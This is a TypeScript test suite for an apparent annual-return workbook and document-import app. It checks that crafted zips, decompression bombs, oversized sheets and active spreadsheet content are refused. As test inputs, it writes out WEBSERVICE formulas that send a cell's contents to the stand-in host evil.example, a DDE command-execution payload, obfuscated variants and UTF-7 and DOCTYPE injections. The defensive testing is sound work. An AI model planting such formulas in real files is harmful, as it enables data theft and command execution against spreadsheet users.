import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { readFileSync } from 'node:fs';
import JSZip from 'jszip';
import { describe, expect, it } from 'vitest';
import { readFilingInfo } from '../src/server/ar1/filing-info';
import { readPackage, readText, writePackage, type ZipEntry } from '../src/server/ar1/zip';
import { openFile } from '../src/server/imports/readers';
import { gatewayCaller, type GatewayConfig } from '../src/server/imports/gateway';
import { defaultImportSettings } from '../src/domain/imports';
import { attachment } from '../src/server/http';
import { parseFile } from '../src/server/parse';
import { csvCell } from '../src/domain/resolution/records';
import { assertUnpacksWithin, readZipDirectory } from '../src/server/zip-directory';

const blank = readFileSync('tests/fixtures/ar1/blank-first-return.xlsx');
const zipped = async (files: Record<string, string>) => {
  const zip = new JSZip();
  for (const [name, text] of Object.entries(files)) zip.file(name, text);
  return zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
};

describe('crafted zip files', () => {
  it('refuses entries that share the same stored bytes', () => {
    const bytes = Buffer.from(
      writePackage({
        entries: ['a', 'b'].map((name) => ({
          name,
          method: 0,
          crc: 0,
          size: 4,
          raw: Buffer.from('data'),
          data: null,
          time: 0,
          date: 0,
          flags: 0,
        })),
      }),
    );
    expect(readZipDirectory(bytes)).toHaveLength(2);
    // The second directory entry now points at the first one's bytes.
    const second = bytes.lastIndexOf('PK\x01\x02', bytes.length, 'latin1');
    bytes.writeUInt32LE(0, second + 42);
    expect(() => readZipDirectory(bytes)).toThrow('damaged');
  });
  it('refuses a repeated name, a wrong count and bytes before the first entry', async () => {
    const bytes = await zipped({ 'a.xml': '1', 'b.xml': '2' });
    const count = Buffer.from(bytes);
    count.writeUInt16LE(1, count.length - 12);
    expect(() => readZipDirectory(count)).toThrow('damaged');
    const twice = Buffer.from(bytes.toString('latin1').replaceAll('b.xml', 'A.xml'), 'latin1');
    expect(() => readZipDirectory(twice)).toThrow('damaged');
    expect(() => readZipDirectory(Buffer.concat([Buffer.from('x'), bytes]))).toThrow('damaged');
  });
  it('measures what a file really unpacks to', async () => {
    const bytes = await zipped({ 'a.xml': ' '.repeat(2_000_000) });
    const at = bytes.lastIndexOf('PK\x01\x02', bytes.length, 'latin1');
    bytes.writeUInt32LE(5, at + 24);
    const limits = { totalBytes: 1e7, xmlBytes: 1e6 };
    await expect(assertUnpacksWithin(bytes, limits)).rejects.toThrow('too large');
    await expect(assertUnpacksWithin(bytes, { ...limits, xmlBytes: 3e6 })).resolves.toBeUndefined();
  });
  it('refuses names that differ between headers, and markup named as a picture', async () => {
    const bytes = await zipped({ 'word/document.xml': `<a>${' '.repeat(2_000_000)}</a>` });
    const limits = { totalBytes: 1e7, xmlBytes: 1e6 };
    const at = bytes.lastIndexOf('word/document.xml', bytes.length, 'latin1');
    bytes.write('word/document.bin', at, 'latin1');
    await expect(assertUnpacksWithin(bytes, limits)).rejects.toThrow('damaged');
    const named = await zipped({ 'word/document.bin': `\n<a>${' '.repeat(2_000_000)}</a>` });
    await expect(assertUnpacksWithin(named, limits)).rejects.toThrow('too large');
    const picture = await zipped({ 'word/media/a.png': '\x89PNG'.padEnd(2_000_000) });
    await expect(assertUnpacksWithin(picture, limits)).resolves.toBeUndefined();
  });
  it('stops an import file that unpacks past the limit', async () => {
    const bytes = await zipped({ 'word/document.xml': ' '.repeat(25_000_000) });
    await expect(openFile('word', 'a.docx', bytes)).rejects.toThrow('too large once unpacked');
  });
});

describe('the thread that opens files', () => {
  it('is ended when a file takes too long or too much memory, and the app carries on', async () => {
    const sheet =
      '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData/>' +
      '<mergeCells count="1"><mergeCell ref="A1:XFD1048576"/></mergeCells></worksheet>';
    const rel = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships';
    const bytes = await zipped({
      'xl/workbook.xml': `<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="${rel}"><sheets><sheet name="A" sheetId="1" r:id="rId1"/></sheets></workbook>`,
      'xl/_rels/workbook.xml.rels': `<Relationships><Relationship Id="rId1" Type="${rel}/worksheet" Target="worksheets/sheet1.xml"/></Relationships>`,
      'xl/worksheets/sheet1.xml': sheet,
    });
    let ticks = 0;
    const timer = setInterval(() => ticks++, 20);
    // One merged range over the whole sheet: a cell object for each of 17 billion cells.
    await expect(
      parseFile('excel', bytes, {}, { ms: 3000, heapMb: 128, growthMb: 512 }),
    ).rejects.toThrow(/too much memory|too long/);
    clearInterval(timer);
    expect(ticks).toBeGreaterThan(5);
    expect(await parseFile('word', await zipped({}), {}).catch((e) => e.reason)).toMatch(/damaged/);
  });
});

describe('active content in an annual return workbook', () => {
  const altered = (edit: (entries: ZipEntry[]) => void) => {
    const pkg = readPackage(blank);
    edit(pkg.entries);
    return writePackage(pkg);
  };
  const add = (name: string, content: string) => (entries: ZipEntry[]) =>
    void entries.push({ ...entries[0], name, data: Buffer.from(content) });
  const replace = (name: string, change: (xml: string) => string) =>
    altered((entries) => {
      const entry = entries.find((e) => e.name === name)!;
      const pkg = readPackage(blank);
      const text = pkg.entries.find((e) => e.name === name)!;
      entry.data = Buffer.from(change(inflate(text)));
    });
  const inflate = (entry: ZipEntry) => {
    const pkg = { entries: [entry] };
    return readText(pkg, entry.name);
  };
  const refused = 'contains macros or embedded objects';
  it('refuses parts mTool never writes, whatever their folder or letter case', () => {
    expect(readFilingInfo(blank).E24).toBe('AR1');
    for (const name of ['xl/ctl/evil.xml', 'xl/_rels/other.RELS', 'xl/connections.xml', 'XL/a.bin'])
      expect(() => readFilingInfo(altered(add(name, '<a/>'))), name).toThrow(refused);
    expect(() => readFilingInfo(altered(add('XL/Workbook.xml', '<a/>')))).toThrow();
  });
  it('checks malformed markup in linear time', () => {
    for (const junk of ['<f '.repeat(1_000_000), `<f>${'A'.repeat(3_000_000)}</f>`]) {
      const bytes = replace('xl/worksheets/sheet1.xml', (xml) =>
        xml.replace('</worksheet>', `${junk}</worksheet>`),
      );
      const started = performance.now();
      expect(() => readFilingInfo(bytes)).toThrow(refused);
      expect(performance.now() - started).toBeLessThan(1500);
    }
  });
  it('refuses prefixed links, network formulas and hidden encodings', () => {
    const sheet = 'xl/worksheets/sheet1.xml';
    const cell = (f: string) => (xml: string) =>
      xml.replace('</worksheet>', `<c r="A1"><f>${f}</f></c></worksheet>`);
    for (const formula of [
      'WEBSERVICE("https://evil.example/"&amp;A1)',
      '_xlfn.WEBSERVICE("https://evil.example/")',
      '&#87;EBSERVICE("https://evil.example/")',
      "cmd|'/c calc'!A1",
      'HYPERLINK("https://evil.example/")',
      '<![CDATA[WEBSERVICE("https://evil.example/")]]>',
      'WEB<!-- -->SERVICE("https://evil.example/")',
      'WEB<b/>SERVICE("https://evil.example/")',
    ])
      expect(() => readFilingInfo(replace(sheet, cell(formula))), formula).toThrow(refused);
    expect(() => readFilingInfo(replace(sheet, cell('SUM(A1:A2)')))).not.toThrow();
    const link = 'xl/externalLinks/externalLink1.xml';
    for (const change of [
      (xml: string) => xml.replace('</externalLink>', '<x:ddeLink/></externalLink>'),
      (xml: string) => xml.replace(/encoding="[^"]*"/, 'encoding="UTF-7"'),
      (xml: string) => xml.replace(/\?>/, '?><!DOCTYPE a>'),
    ])
      expect(() => readFilingInfo(replace(link, change))).toThrow(refused);
  });
});

describe('the model gateway', () => {
  it('does not follow a redirect, and counts tokens a gateway leaves out', async () => {
    const seen: string[] = [];
    const server = createServer((req, res) => {
      seen.push(req.url!);
      if (req.url === '/away/responses')
        return void res.writeHead(307, { location: '/elsewhere' }).end();
      res.setHeader('content-type', 'application/json');
      res.end(JSON.stringify({ output: [{ type: 'message', content: [] }] }));
    });
    await new Promise<void>((done) => server.listen(0, '127.0.0.1', done));
    const base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
    const config = (path: string): GatewayConfig => ({
      ...defaultImportSettings,
      gatewayUrl: base + path,
      model: 'm',
      apiKey: 'test',
    });
    const input = [{ role: 'user', content: 'x'.repeat(4000) }];
    await expect(gatewayCaller(config('/away'), [])({ input })).rejects.toMatchObject({
      failure: 'setup',
    });
    expect(seen).toEqual(['/away/responses']);
    const reply = await gatewayCaller(config('/v1'), [])({ input });
    expect(reply.usage.inputTokens).toBeGreaterThan(1000);
    server.close();
  });
});

describe('names and exports', () => {
  it('sends a file whose name was cut through an emoji', () => {
    expect(attachment('a\ud83d.pdf')).toContain("filename*=UTF-8''a%EF%BF%BD.pdf");
  });
  it('neutralises a formula behind spaces or a new line', () => {
    for (const text of ['=1+1', '  =1+1', '\n=1+1', '\t@x'])
      expect(csvCell(text)).toBe(`"'${text}"`);
    expect(csvCell('Plain')).toBe('"Plain"');
  });
});
